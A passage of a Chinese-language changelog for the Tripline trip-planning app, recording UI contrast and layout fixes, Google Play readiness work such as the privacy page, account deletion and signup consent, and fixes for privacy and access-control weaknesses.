  icon/label 的補償陰影減弱但保留 —— 地圖衛星圖這類雜底仍需要分離度。

### Added
- **登入頁左上角 Tripline 連回首頁**（owner 2026-07-21）—— `/login` 先前沒有
  任何回首頁的出口，未登入訪客從搜尋或分享連結落到這裡只能登入或關掉。
  v2.57.0 才剛加了未登入首頁，登入頁卻連不過去。用 `<a href="/">` 而非
  `navigate()`，中鍵／右鍵開新分頁才正常。

## [2.57.3] - 2026-07-21

### Fixed
- **側邊欄「尚無行程」、行程切換器只顯示 tripId**（owner 回報的 prod 回歸）——
  v2.57.1 把既有行程改為不公開後，三個地方同時空掉。
  - 根因不是 v2.57.1，是這三處**本來就取錯來源**，一直用「全站公開行程」
    冒充「我的行程」。過去看起來能用，純粹因為前端建立行程時寫死
    `published: 1`（v2.57.0 已移除）。
  - `src/hooks/useMyTrips.ts` 打 `/api/trips?all=1` —— 但 `all=1` 需要
    `ops:trips:read` service-token scope，一般使用者拿不到，於是**靜默降級**
    成只回 published 行程。
  - `src/pages/TripPage.tsx` 打 `/api/trips`，那支永遠只回 `published = 1`。
  - `src/lib/resolveTripId.ts` 的 fallback 是 `find(t => t.published === 1)`，
    回 undefined 後連預設行程都導不了。
  - 三處全部改用 `/api/my-trips`（`FROM trip_permissions WHERE user_id = ?`，
    純看權限）。
- **`isTripListItem` 不再要求 `published` 欄位** —— `/api/my-trips` 不回該欄，
  留著會讓每一筆都被 filter 掉、清單靜默清空。這個 guard 先前也曾因為把
  `owner` 列為必要而讓匿名檢視公開行程時整頁全空；只檢查真正會用到的欄位
  （`tripId` / `name`）。

## [2.57.2] - 2026-07-21

### Added
- **隱私權政策的刪除帳號段落加錨點** `#delete-account` —— Google Play Console
  的「帳號刪除網址」欄位需要一個未登入可讀、說明如何刪除帳號的網址。不需要獨立
  頁面，但要能深連。審核員是從錨點跳進來的，所以該段自己補齊「刪什麼、留什麼」，
  不再只依賴上面的「留多久」章節。
  填入 Play Console 的網址：`https://trip-planner-dby.pages.dev/privacy#delete-account`

### Changed
- **既有帳號的個資條款同意標記為沿用**（migration 0090，owner 決策）——
  2026-07-21 前建立的帳號回填同意紀錄，不另做補問流程。
  - 版本字串刻意標記 `2026-07-20-grandfathered`，**不與真實同意共用同一個值**。
    0088 加這兩欄的唯一目的是留下證據；沿用若寫成與實際勾選一模一樣，欄位就
    失去證據價值，日後也分不清哪些是真的。
    查真實同意者：`WHERE privacy_policy_version NOT LIKE '%-grandfathered'`
  - 只更新 `privacy_consent_at IS NULL` 的列 —— 冪等，且不覆寫 v2.57.0 上線後
    真正勾選同意而註冊的紀錄。
  - 隱私權政策「政策變更」章節同步揭露沿用一事。沒有那段揭露，回填的時間戳
    就只是一個沒有依據的值。

## [2.57.1] - 2026-07-21

### Security
- **既有 10 個行程改為不公開**（migration 0089）—— v2.57.0 把新建行程的預設改成
  不公開，但既有資料仍是 `published = 1`。`published` 不只是「出現在公開清單」，
  它同時是 `/api/trips/:id/*` 的讀取權限閘門（`requireTripReadAccess`）——
  published 的行程，任何人只要知道 tripId 就能匿名讀完整內容，含航班編號、
  訂房編號與緊急聯絡人電話。
  - 共編者不受影響（走 `trip_permissions`，與 published 無關）
  - `/s/:token` 分享連結不受影響（獨立路徑，不看 published）
  - 僅「拿著 `/trips/<id>` 直接連結的匿名訪客」失去存取，這正是本次意圖
  - migration 列出明確 ID 而非 blanket `UPDATE trips SET published = 0`：
    自我記錄動了哪 10 筆、可精確還原（`rollback/0089_*`）、且不會誤傷日後
    刻意公開的行程。

## [2.57.0] - 2026-07-21

Google Play 上架整備。原本 5 項需求，盤點後補到 7 項 —— 帳號刪除是 Google Play
強制要求但專案完全沒有，註冊同意個資條款是 owner 追加。過程中撞到三個 prod 實際
問題，一併處理。

### Added
- **未登入首頁 `/`**（`LandingPage`）—— 原本 `/` 落到 wildcard → `/trips` → `/login`，
  訪客看不到任何功能說明。插畫全部 inline SVG，維持 DESIGN.md L284「全站不做照片
  ／artwork」的零圖片檔前提（有測試擋住 `<img>`）。
- **隱私權政策頁 `/privacy`**（`PrivacyPage`）—— 未登入可讀。`SignupPage` 的同意
  連結、`AccountPage` 入口、Flutter 註冊畫面、Google Play Console 欄位，四處都指向
  這裡，先前全是 404。
  - 內容**逐條對照程式行為**而非照抄 mockup。草稿寫的 7 項保留期只有「共編邀請
    30 天」為真（`invitation-cleanup.yml` 有跑）；其餘 6 項連同「逾期自動清除」全部
    不成立 —— 那些清理都在 `scripts/auth-cleanup.js`，而該檔**沒有任何排程**，
    `daily-report.js` 的 `cleanupOldLogs` 又已改 no-op 交棒給它，等於兩邊都沒人做。
  - 揭露跨境傳輸（Sentry 資料在美國）與寄信路徑（驗證信／重設信／共編邀請信經
    自架主機再由 Gmail SMTP 寄出，被邀請第三方的 email 也走這條）。
  - 14 條測試鎖住「不得出現與程式行為不符的陳述」，含直接斷言頁面不能出現
    「逾期自動清除」。
- **帳號刪除**（Google Play 強制項）—— `GET /api/account` 影響預覽 +
  `DELETE /api/account`，`AccountPage` 有可達入口。逐表顯式刪除而非依賴 CASCADE：
  live schema 有 6 張表帶 `trip_id` 卻無 trips 外鍵、14 張表帶身分卻無 users 外鍵。
  D1 無跨 statement 交易，順序刻意由外圍往 `users` 收 —— 中斷時殘留孤兒資料，
  而非「使用者已刪但個資還在」。函式冪等。二次確認：有密碼者輸入密碼、
  純 OAuth 者輸入 `DELETE`。
- **註冊需同意個資條款**（migration 0088）—— 記錄 `privacy_consent_at` +
  `privacy_policy_version`。前端勾選框擋不住直接打 API，也在 DB 留不下證據，
  所以後端一併擋（`SIGNUP_CONSENT_REQUIRED`，排在 rate limit 之前）。兩欄可為
  NULL 是刻意的：既有使用者是「無同意紀錄」，不等於「已同意」。
- **帳號頁版本資訊** —— `scripts/app-version.mjs` 作為版本／commit 單一來源。
  `vitest.config.js` 是獨立設定、不吃 `vite.config.ts` 的 `define`，兩邊都要注入
  （已加測試守住這個不變量）。
- **Google Play 送審 demo 帳號** —— `scripts/seed-demo-account.mjs` 走 HTTP
  signup + import 建立，不需 Cloudflare API token。
- **`src/lib/tripId.ts`** —— 行程 ID 產生的單一來源。

### Changed
- **行程 ID 規則移往後端**（**breaking**）—— `POST /api/trips` 送 `id` 一律回 400。
  owner 由 demo 行程編號 `imp-62a83969-...` 不合慣例而發現：建立走前端 `genTripId`
  （`trip-bp5o`），匯入走後端寫死 `imp-<uuid>`，同一系統長出兩種慣例。
  - 不留相容模式。拒絕而非默默忽略 —— 忽略會讓呼叫端拿自己那個 id 去導頁而 404，
    變成「建立成功但看不到」的隱性 bug。
  - 後綴改 crypto 亂數而非照抄前端的 `Date.now().slice(-4)`（同毫秒會撞，而匯入
    路徑沒有唯一性檢查）。撞號由 `generateUniqueTripId` 自動重生，不再對呼叫端拋
    `DATA_CONFLICT` —— 呼叫端已無從選擇 id，怪它撞號沒有道理也無法自救。
  - ⚠️ **Flutter 端需同步修改**，見 `docs/api/flutter-store-readiness.md`。
- **新建行程預設不公開** —— 前端原本寫死 `published: 1`，於是每個新行程立刻進
  未登入可讀的公開清單。使用者不會預期「建立」等於「發佈」。共編不受影響 ——
  `/api/my-trips` 純看 `trip_permissions`，`published` 只控制公開清單。

### Security
- **`GET /api/trips` 不再回傳擁有者 email 與顯示名稱** —— 2026-07-16 修過匿名情境，
  但門檻只設到「已登入」，而註冊人人都能做。實測：用當天新註冊的帳號打 prod，
  撈到與該帳號毫無關係的第三方 email。直接移除兩欄而非加權限判斷 —— 這兩欄在本
  端點沒有任何 consumer（前端讀 `/api/my-trips`），留著的唯一作用就是外洩。
- **第三方 OAuth token 現在需要行程 scope** —— `hasPermission` /
  `requireTripReadAccess` / `hasWritePermission` 原本完全不看 scope，使用者在授權
  畫面只同意「openid 識別身分」，該第三方實際能讀寫他全部行程。改採三分法而非
  單純 require scope：`mint-restricted` 發給自家 AI pipeline 的 token 是 `scopes: []`，
  天真加 gate 會把「用對話改行程」整條線打掛。第一方判定用共用常數而非選填 env
  （用 env 時 `oauth-downscope` 整合測試直接 403）。
- **告警與稽核紀錄的 email 改存遮罩版**（`functions/api/_pii.ts`）—— 6 處套用。
  其中 `permissions.ts` 送的是**被邀請的第三方** email，那人還不是使用者、
  從沒同意過任何條款，卻被送進境外 Telegram 群。

### Fixed
- `.gitignore` 原本只擋精確的 `.dev.vars`，擋不住 `.dev.vars.qa-backup` 這類帶密鑰
  的副本 → 改 `.dev.vars.*` + `!.dev.vars.example`。
- `_middleware.ts` 註解仍寫「Mapbox Directions proxy」，實際 v2.23.0 已遷 Google
  Routes。過時註解正是本次隱私稽核第三方盤點被誤導的來源。
- `naming-convention.test.js` 的 `id AS tripId` 斷言原本依賴「檔案裡剛好有個
  SELECT 排在欄位清單前面」，重構後假紅。改為不綁原始碼文字順序。

## [2.56.12] - 2026-07-20

### Fixed（v2.56.9「全版」的 regression — master CI e2e 抓到）
v2.56.9 拿掉 `.app-shell-main` 的 88px 保留讓功能頁全版鋪底後，底部 tab 這個 **fixed overlay**
直接壓在內容上，產生兩個實際可觸的問題（master CI `map-bottom-tabs` e2e 失敗實證：
`<a class=tp-global-bottom-nav-btn> from <nav class=app-shell-bottom-nav> subtree intercepts
pointer events`）。與 `AppShell` 檔頭記載的舊事故（form confirm 被 bottom-nav 攔截，22+ master
CI runs）同型。

- **透明 tab 整塊攔截點擊** → `.app-shell-bottom-nav` 加 `pointer-events: none`、
  `.tp-global-bottom-nav-btn` 加 `pointer-events: auto`。透明處的點擊穿透到下方內容，
  tab icon 本身仍可按。
- **地圖頁浮底 POI 卡掉進 tab 區域** → 改全版前 main 的 88px padding 把 map wrap 底邊往上推，
  卡片剛好落在 tab 之上；全版後 wrap 延伸到螢幕底，卡片與 tab 重疊、按不準。比照 ChatPage
  composer，`.map-page-cards` 的 bottom 加 `var(--nav-overlay-h, 0px)` 讓位
  （桌機 tab 隱藏 / 操作頁不顯 tab 時該值為 0，不受影響）。
- 驗證：本地 playwright `map-bottom-tabs` 由「intercepts pointer events」→ 通過；完整
  mobile-chrome e2e 44 passed（唯一失敗 `add-custom-stop-page` 經與改動前 commit 比對為
  **既有本地環境問題、非本次 regression**）。tsc + 全套 unit 3783 全綠。

## [2.56.11] - 2026-07-20

### Changed（⑫ 淺色 HIG 稽核 — B 組：owner 拍板的視覺取捨）
承 v2.56.10 的 A 組。B 組兩項會改變整體視覺感受，故先呈報 owner，**owner 選定「餘裕」＋「#94795E」**。

- **主要按鈕填色**：柔褐底 + 白字只有 3.77 未達 AA（深色同一顆鈕 7.12 → 淺色反而比深色難讀）。
  新增 `--color-accent-fill`：淺色 `#8A6038`（白字 **5.51** ✅），深色維持 `#CBA06E`（深字 7.12 本已通過）。
  - 以腳本掃描全 codebase 的 `{...}` 區塊，**只改「同一 rule 內同時有 accent 底 + 白字（`accent-foreground` 或硬編 `#fff`）」者**
    → 66 個填色區塊 / 34 檔（主按鈕、側欄 active、底部 tab 選中膠囊、各 Modal、chat 泡泡…），
    連同該區塊的 `border-color` 一併對齊。**裝飾用途（圓點、進度條、tint bar）14 處維持 `--color-accent` 不動。**
- **互動控制項邊界**：輸入框與 outline 按鈕的背景與頁面同為奶油色，邊框是唯一的「可輸入／可按」線索，
  卻只有 1.28，違反 WCAG 1.4.11（≥3.0）。新增 `--color-border-control`：淺色 `#94795E`
  （頁面 3.95 / 卡片 3.72 / 深一階底 3.40，**三種表面都過**），深色 `#7C7C80`（`#48484A` 原本只有
  1.86/1.53 也不合格 → 新值 4.09/3.35 ✅）。
  - 涵蓋 `.tp-input-long` / `.tp-input-short` / 全域 `:where(input,textarea,select)` / `.tp-btn` /
    `.tp-form-row > input|textarea` / `_tripFormStyles` / `InputModal` 取消鈕 / TripSelect trigger /
    各頁自訂輸入框（chat / 帳號改名 / 搜尋 / 備註…）共 21 處。
  - **純容器與裝飾維持 `--color-border` 不動**（`.tp-rail-dot` 編號圓圈、下拉清單容器、modal 容器、
    分隔線）—— 這些豁免於 1.4.11。
- 背景色一律未動，奶油底身分保留；色相全部維持 terracotta，僅壓明度。
- 4 個 source-lock 測試（chat avatar / desktop sidebar / bottom nav / health CTA）同步改鎖 `-fill`。
- **tsc + 全套 unit 3783 全綠**；真瀏覽器（390）淺／深色皆驗：輸入框邊界可辨、主鈕白字對比足、
  深色 token 正確切成淺值。

## [2.56.10] - 2026-07-20

### Fixed（⑫ 淺色 HIG 稽核 — A 組：文字對比，視覺重量幾乎不變）
owner「用 HIG 審核淺色模式可以調整的項目」→ 跑 5 面向多 agent 稽核 + 對抗式驗證（29 agents，
14 項存活，去重後 6 個實質問題）。本版落地 **A 組**（WCAG 客觀失分、不改品牌觀感的部分）；
B 組（主 CTA 填色、控件邊框，會改變整體視覺重量）另附清單待 owner 拍板。

- **accent 當文字只有 3.66，未達 WCAG AA 4.5** → 新增前景專用 token（同色相僅壓明度，不換色系）：
  - `--color-accent-text: #8A6038`（on bg 5.35 / secondary 5.04 / accent-subtle 4.74 ✅）
  - `--color-accent-text-on-tonal: #7A5430`（疊 tonal/玻璃底如 day tab 選中 ≈#EFE3D4 = 5.29 ✅；
    該底上 #8A6038 僅 4.36，故另立一階）
  - 深色對應為**淺**值 `#E0BC90`（on #1C1C1E 9.53 ✅），避免深底疊深字破版。
  - 改用處（僅文字／連結／選中標籤）：`[data-reply-content] a`、hero eyebrow、`.tp-hero-chip`、
    `.tp-bottom-nav-btn.is-active`、`.tp-hint-link`、`.tp-map-day-tab.is-active`（→ on-tonal）、
    `.tp-titlebar-trip-row.is-active`、`.poi-add-link`、登入/註冊/忘記密碼/重設密碼頁的
    footer 連結、`.tp-account-hero-name-edit:hover`。
  - **不動**：填色、邊框、裝飾圓點（brand dot / `.tp-rail-poi-meta-star` / 拖曳 grip）、
    純 icon（走 WCAG 非文字 3.0 門檻，3.66/3.77 本已通過）。
- **語意色當文字全站不可讀**（success 純底 2.98 / 淡底 2.62、warning 純底 2.37 / 淡底 2.14）→
  新增 `--color-success-deep: #07795C`（5.22 / 4.60 ✅）、`--color-warning-deep: #A35A00`
  （5.07 / 4.59 ✅），深色對應同樣為淺值。規則：**淡底上的文字用 -deep，實心填色與圓點用 base**。
  改用處：`.tp-collab-badge-owner`（原 2.62）、`.tp-pw-check-ok`、`AlertPanel` warning 標題與內文
  （原本開發者已私下用 `color-mix(... 70%, black)` 手動壓暗仍只有 4.11 → 換成 token，
  順帶修好深色下該 color-mix 會把亮橘壓暗的問題）。
- 所有色值以獨立 WCAG 計算複驗過（非採信 agent 自述）。真瀏覽器（390）驗淺／深色 token 皆正確
  解析、day tab 選中實測 `rgb(122,84,48)`。tsc + 相關 unit 82 綠。

## [2.56.9] - 2026-07-20

### Changed（owner：功能頁全版）
- **功能 tab 下方改為全版該功能頁面**（owner「功能 tab 下方應該是全版該功能頁面，如行程/地圖/
  收藏/AI聊天」）。底部 tab 在 v2.56.6（⑥）已改全透明，但 `.app-shell-main` 仍為它保留
  `padding-bottom: 88px` → 內容被切掉、下方留一條空白奶油帶浮著 tab（實測收藏頁捲到底，最後
  一張卡被硬切在 y755）。
  - `.app-shell-main` **不再保留**該空間 → 四個功能頁（行程/地圖/收藏/AI聊天）鋪滿到螢幕底，
    透明 tab 浮在內容之上、內容從 tab 之間透出（iOS 慣例）。地圖頁本來就是 full-bleed，現在
    其餘三頁對齊。
  - 新增 `--nav-overlay-h`（`.app-shell` 預設 `0px`；手機且 `data-has-bottom-nav="true"` 時
    = `--nav-height-mobile`）給「底部有互動元件、被 tab 蓋住會壞掉」的頁面自行讓位。
    `ChatPage .tp-chat-shell` 用它保護輸入 composer（實測 inputBottom 746 < navTop 774，不重疊）；
    桌機 tab 隱藏、操作頁 drill-down 不顯 tab 時皆為 0，不受影響。
  - 真瀏覽器（390）驗：收藏/行程/行程內頁 `padding-bottom: 0` 且捲到底內容鋪滿；聊天 composer
    仍在 tab 之上可用。tsc + shell/token unit 8 綠。

## [2.56.8] - 2026-07-20

### Fixed（⑦ 補修 — prod 實機 QA 抓到）
- **地圖縮放鍵仍被 day tab 蓋住**（owner ⑦ 未修完）。v2.56.3 只修掉「浮動 titlebar 遮擋」
  （`.map-page-body` 改從 `--titlebar-h` 起算），但 **prod 實機量測**發現浮頂的 day tab 玻璃膠囊
  才是主要遮擋源：`+` 放大鍵 y=67–107 vs 膠囊 y=68–112（x 12–367 近滿寬）→ `+` 完全被蓋、
  `−` 頂端也被壓 4px。localhost 因 Google Maps referer 限制地圖降級成奶油底、量不到縮放鍵，
  故本地驗不出來，需 prod 真地圖才發現。
- 修法：`MapPage` 顯式傳 `zoomControlPosition="RIGHT_CENTER"` 給 `TpMap`（原本沒傳 → 吃
  `useGoogleMap` 預設 `TOP_LEFT`）。full-bleed 地圖上緣被 day tab、下緣被浮底 POI 卡、右下被
  `MapFabs`（`right:16 bottom:16`）佔用 → **右側垂直中段是唯一乾淨區**。用 Google 官方
  `ControlPosition.RIGHT_CENTER`，不去 hack Google 內部 class（`.gm-bundled-control`）以免
  Google 改版即碎。
- `useGoogleMap` / `TpMap` 的 `zoomControlPosition` 型別補上 `LEFT_CENTER | RIGHT_CENTER`；
  測試 mock `google-maps.ts` 的 `ControlPosition` 補這兩個 key（原本缺 → position 會變 `undefined`）。

## [2.56.7] - 2026-07-20

### Changed（owner 回報批次 1：⑨ 連續捲動切天）
- **⑨ 行程改「連續捲動切上下天 + day tab 連動」**（owner 選 A：連續堆疊 + scroll-spy）——
  **回退 rev2 單日檢視**（`57814b67`）。TripPage 從「只 render 當前 day」改回 `dayNums.map` 堆疊
  render 全部天：往下捲自然進下一天，scroll-spy 依 day header 位置更新 active day + DAY tab 高亮 +
  hash。復原 `findScrollContainer` / `scrollDayRef` / scroll-spy effect（`.app-shell-main` 為 scroll
  container）；`handleSwitchDay` 從「捲回頂」改回 `scrollToDay`（全天已 render，找得到 header）。
  - **deep-link 防護**（原 57814b67 移除 scroll-spy 想修的 bug：scroll-spy 在載入時強制 switchDay(1)
    蓋掉 `#dayN`/`?focusDay`）：改在 scroll-spy 的 switchDay + hash 加 `manualScrollTs 600ms` gate —
    點 DAY tab / deep-link / today / scroll-restore 定位後 600ms 內 scroll-spy 不搶回，讓程式化捲動
    安定、不蓋正確選天。auto-locate effect 開頭設 `manualScrollTs`，涵蓋所有初始定位分支。
  - 真瀏覽器（390，沖繩七日）驗：14 day header 全 render（scrollHeight 8223）· 捲到 3000px →
    active DAY 4 + hash #day4 · 點 DAY 5 → 捲到 day5 + 高亮不被搶 · deep-link #day3 → 落 DAY 03。
  - source-lock 測試 `trip-page-one-day-view` → 改名 `trip-page-continuous-scroll`（鎖：dayNums.map
    堆疊 + scroll-spy 在場 + scrollToDay + manualScrollTs gate）。tsc + 136+ 相關 unit 綠。
  - mockup Section 01（`2026-07-17-v3-desktop-prototype.html` 單日）由 owner 此決策 supersede；
    DESIGN.md 無單日 text 引用（單日僅 aligned to mockup、未成文），故無 DESIGN.md 需改。

## [2.56.6] - 2026-07-20

### Changed（owner 回報批次 1：⑥ 底部 tab 白底）
- **⑥ 底部功能 tab 拿掉白底、透明貼頁**：owner「我不要白底，直接就是在原來的頁面上」。原
  `.tp-global-bottom-nav` 用 `--color-secondary` 62% cream 玻璃 + blur + 邊框 + 落影；在淺色頁
  （行程一覽表 / 地圖 / 收藏）cream 玻璃疊 cream 內容 → 看起來像實心白條、浮動感消失。改：容器
  `background:transparent` + 去邊框/落影/blur → tab 直接貼在頁面上、無白條。icon 加
  `drop-shadow` + label 加 `text-shadow` → 在地圖等雜底上仍讀得出（active accent 高亮膠囊保留、
  不加陰影）。真瀏覽器（390 light + dark）驗：無白條、icon 深淺色皆可讀、選中高亮保留。同步
  更新 `global-bottom-nav-4tab` 測試（原鎖「玻璃膠囊 box-shadow」→ 改鎖「透明 + 無 cream 底 +
  icon drop-shadow」）。

## [2.56.5] - 2026-07-20

### Changed（owner 回報批次 1：⑧ 排序介面）
- **⑧ 排序模式介面重整**：owner「排序模式時 `>` 隱藏，該位置改放排序 icon，讓原來 timeline
  1-2-3 格式不變」。
  - 原本排序模式在 `.tp-rail-item` grid 左邊插一欄 grip（`24px 1fr` → `24px 24px 1fr`），
    導致整條 timeline 的編號 dots 右移一欄（1-2-3 格式跑掉）。移除該 override → 排序模式與
    resting 同 grid，**左邊 1-2-3 dots 位置不變**（實測 normal / sort 兩模式 dotLeft 皆 34px）。
  - 拖曳 grip 從「列首左欄」移進右邊 `.tp-rail-head-actions`（取代 `›` caret 的位置）。
  - 排序模式時右邊展開 caret `›` 隱藏（`.tp-rail-body[data-sort-mode] .tp-rail-caret{display:none}`），
    grip 顯示在同位置 → 排序時右邊是拖曳握把、非展開鈕。
  - grip testid（`timeline-rail-grip-*`）+ aria-label（拖拉排序）+ touch-action pan-y 全保留；
    onClick stopPropagation 防握把點擊冒泡誤觸整列展開。真瀏覽器（390）驗：排序模式 caret 隱藏、
    grip 在右（x321）、dots 不位移。

## [2.56.4] - 2026-07-19

### Changed（owner 回報批次 1，續）
- **⑪ 深色模式「全黑太多、tab 也黑」→ 參考 iOS HIG 抬灰階**：`body.dark` 整條中性灰往上抬一階
  （base `#121214`→`#1C1C1E`／surface `#1C1C1E`→`#2C2C2E`／tertiary→`#3A3A3C`／hover→`#48484A`／
  border→`#48484A`）。舊 base 幾乎純黑、secondary 只亮一階 → 底部 nav 玻璃（secondary 62%）疊近黑
  底也糊成黑；抬階後 base 脫離近黑、nav／卡片／day tab 明顯浮起。同步 dark theme-color meta
  （`useDarkMode` + `public/dark-mode-init.js` FOUC init）與 3 個鎖值測試 + DESIGN.md。foreground
  `#F5F5F7` 對比仍 >14:1。真瀏覽器（390 dark）驗：底不再近黑、三層 elevation 清楚。
- **④ day tab「比照功能tab（底部浮動膠囊）的效果」**：`.tp-map-day-tabs` 改與 `.tp-global-bottom-nav`
  同玻璃材質族 — `--color-secondary` 底（非 background，讓抬亮後的 dark base 上仍以 elevated
  `#2C2C2E` 浮起，非 base-on-base 糊掉）+ `--blur-glass`（三層 glass 一致）+ 較強暖落影 + 亮 specular
  上緣；88% 確保頂端 sticky、內容從下方流過時仍讀得出邊界。

### Fixed
- **② 展開的行程景點「壓在 timeline 上」**：`.tp-rail-detail` 加 `position:relative; z-index:1`。
  展開卡左緣蓋過 timeline spine（`.tp-rail-body::before`，`position:absolute`），而 absolute pseudo
  的 paint order 高過 static 子元素 → 直線原本畫在展開內容「之上」穿過。建 stacking context 後
  展開卡壓在 spine 之上（線在展開區被卡蓋住）。真瀏覽器驗：展開後 spine 不再穿過內容。

## [2.56.3] - 2026-07-19

### Fixed（owner 回報批次 1）
- **timeline route spine 虛線改實線**（`.tp-rail-body::before` repeating-linear-gradient → 實心）。
- **景點 ⋯ 與 ⌄ 兩鈕太近**（`.tp-rail-head-actions` gap 2px → 6px）。
- **手機 trip card ⋯ 蓋到標題文字**（`.tp-trip-card-eyebrow` + `-title` 加 padding-right:26px 讓文字讓開右上 ⋯）。
- **地圖 Google +/- 縮放鍵被浮動 titlebar 蓋**（`.map-page-body` 從 `inset:0` 改 `top:var(--titlebar-h)`，地圖從 titlebar 下開始填；仍 full-bleed 無白帶、day tab 浮頂、POI 浮底）。
- **地圖預設 zoom 12 → 13**（`useGoogleMap`）。
- 驗證：tsc + 全 unit **3783 全綠**；真瀏覽器（390）spine 實線穿 node、card 標題不被蓋、map-body 從 titlebar 下開始。

## [2.56.2] - 2026-07-19

### Fixed
- **timeline 直條虛線桌機仍壓到行程文字**（v2.56.1 只修了手機、漏桌機）：route spine（`.tp-rail-body::before`）預設 `left:55px` 是**舊版有類型 icon tile 欄時的 dot 中心值**，icon tile 移除後 dot 中心左移到 20（桌機）但 spine 沒跟著改 → 桌機（含 3 欄中欄）虛線落在編號 node 右側、壓過行程文字（content 起點 44）。修：預設 spine `left:19`（2px 線中心落 dot 中心 20），手機 override 維持 `left:15`（dot 中心 16）。現桌機 + 手機虛線都穿過編號圓圈、在文字左側 gutter 不壓字。
- 驗證：桌機 3 欄 spine=19 < 文字 44、手機 spine=15 < 文字 36（computed）；真瀏覽器桌機虛線穿過 ①-⑤ node、文字乾淨。tsc 綠 + timeline 159 測試綠。
- **QA 教訓**：v2.56.1 的 audit 用了只有 2 筆 entry 的行程截圖 → 桌機虛線壓字不明顯而漏掉；timeline 類 audit 要用**多筆 entry** 的行程 + 桌機 3 欄視圖才驗得出 spine 對齊。

## [2.56.1] - 2026-07-19

### Changed
- **地圖頁 full-bleed + 浮動玻璃（owner 回報 + mockup sign-off）**：地圖頁原 day tab + POI 卡在地圖下方白帶上，改為 iOS 地圖式 full-bleed —— 地圖填滿、**day tab 玻璃浮頂**（titlebar 下方置中）、**POI 卡玻璃浮底**（從左起排、無白帶）。`.map-page-wrap` 由 flex column 堆疊改 relative 定位容器 + 絕對浮層；`.map-page-body` absolute inset:0 z-index:0 沉底、titlebar z-index:3 浮上。POI 卡改玻璃（88% + blur + 邊界 + 陰影）。桌機三欄維持只中欄有 day tab、右地圖欄無。

### Fixed
- **day tab 玻璃太透明「和底色自重疊」**：`.tp-map-day-tabs` 原 secondary(cream) 72% 疊 cream 頁面底 = cream-on-cream、邊界看不見。改 background 90% + 加深邊框（foreground 12%）+ 浮起陰影 → 明確玻璃膠囊（timeline + 地圖共用）。
- **timeline 直條虛線壓到行程文字**：route spine（`.tp-rail-body::before`）desktop `left:55px` 對齊桌機 dot 中心，手機 padding 縮後 dot 中心=16、內容從 36 起，沿用 55 會落進文字壓字 → 手機加 override `left:15`（線中心對齊 dot）。
- 驗證：tsc（src）✓ · 完整 unit **3783 tests 全綠** · 真瀏覽器逐狀態截圖（390/768/1440）· **3 輪 multi-agent workflow audit 全 0 findings**（R1 基礎版面 / R2 邊界:多天溢出+平板+捲底 / R3 互動:切日+active POI+sticky）。

## [2.56.0] - 2026-07-19

### Changed
- **rev2 桌機 macOS sidebar 改版（§10，owner mockup sign-off）**：primary nav（聊天/行程/地圖/收藏）從底部浮動玻璃膠囊搬進**左 macOS sidebar 頂部**（Music/Mail 形制），桌機隱藏膠囊（`AppShell` @≥1024 `.app-shell-bottom-nav display:none`），**手機維持底部膠囊 + 無 sidebar**。sidebar 改 **vibrancy 暖奶油半透明**（`color-mix(--color-background 72%)` + `backdrop-filter: blur(30px)`，走主 app token 自動 light/dark adapt；舊固定深棕 `--color-sidebar-*` 退役）。primary IA + active 判定抽到 `navItems.ts` 單一來源（`GlobalBottomNav` + `DesktopSidebar` 共用）。
- **表單頁桌機滿寬（§10.4）**：account 設定分區桌機 2-col grid（hero 收窄置中）；new-trip 加寬 880px。
- **子頁 toolbar 返回（§10.5）**：collab/explore 用 `TitleBar backLabelVisible` → macOS toolbar 式「‹ 返回」可見文字（opt-in，不動行程詳情 icon-only back）。

### Fixed
- **地圖 auth 失敗優雅降級（§6）**：`useGoogleMap` 註冊 `window.gm_authFailure`（Google referer/key 未授權官方 callback）→ setLoadError + setMap(null) + authFailed race gate；`TpMap` 顯「地圖暫停服務」placeholder，行程其他功能正常。根治 localhost 非授權 referer 整頁崩潰。
- **行程一覽 filter tab「一片白色」（§2）**：容器與 active thumb 幾乎同色 → 改暖底 track + inset border + thumb 浮起陰影，segmented control 清楚可辨。
- **操作堆疊中欄 day-tabs 蓋 day-header（§8.1）**：noShell 中欄無 titlebar，`.tp-stack-mid` override sticky top:8px，消除膠囊蓋日期/停留點。
- **favorites**：探索鈕 icon 改非放大鏡（消與搜尋列重複，§6b）；卡片動作列 `margin-top:auto` pin 卡底對齊（§8.3）；選取 label 保底 44pt（§9.2）。
- **HIG**：more-menu ⋮ → iOS 水平 …（§9.1）；explore POI 卡 ❤/➕ 44pt（§9.2）；signup 密碼常駐 helper（§9.3）；換景點 disabled 主鈕對比（§9.4）；行程明細 titlebar「新增景點」icon-only 讓標題可讀（§9.5）；login/signup 裝飾圓改軟漸層（§8.4）。
- **§8.2/§8.5**（桌機操作頁 nav 被 panel 切 / new-trip 底部 nav bleed）由桌機膠囊隱藏一併解決。
- **手機帳號頁最後一列被底部膠囊蓋**（帳號頁自成 scroll 容器、底部 padding 不足）→ `.tp-account-inner` 加 `var(--nav-height-mobile)` clearance（桌機 @1024 收回）。
- **編輯時間 popover「抵達/離開」標籤折行**（flex 壓成 min-content）→ `.tp-rail-time-pop-label` `white-space:nowrap` + `flex-shrink:0`。
- 驗證：tsc（src + functions）✓ · 完整 unit **3783 tests 全綠** · 真瀏覽器逐頁 + 逐操作截圖（1440 + 390）· **多輪 multi-agent workflow audit 全收斂到 0**：靜態頁 3 輪（R1 3 findings→修 / R2 1 MEDIUM→修 / R3 0）+ 操作畫面 3 輪（25 操作 UI：選單/modal/新增/編輯/刪除/複製移動/共編/健檢/列印/分享/匯出 + 手機版；R1 4 全偽陽性 / R2 1 LOW→修 / R3 0）· `openspec validate rev2-visual-fidelity --strict` 過。

## [2.55.101] - 2026-07-18

### Changed
- **rev2 停留卡精確對齊 mockup Section 02 微調**（逐條對照 `docs/artifacts/2026-07-17-v3-desktop-prototype.html` 停留卡 CSS）：
  - 標題 `.tp-rail-name`（mockup `.stop-n`）：weight 700 → **500（medium，Apple Music track row 質感，非 bold）** + letter-spacing `-0.01em` → **`-0.012em`**（SF 式緊排）；選中 `[data-expanded]` → 600。
  - 副標 `.tp-rail-sub`（mockup `.stop-s`）：加 `letter-spacing: -0.006em`。
  - **內縮分隔線**（mockup `.stop-c::after`）：列間 hairline 從全寬 `border-bottom` 改 `.tp-rail-item::after`（`left: 44px` 桌機 / `36px` 手機 = padding+node+gap，對齊文字起點），hover/展開/末列隱藏。Apple 列表簽名細節。
  - DESIGN.md Stop Card 段同步（標題 500 medium 為 card-title 700 的 Apple Music track row 例外 + 內縮分隔線）。
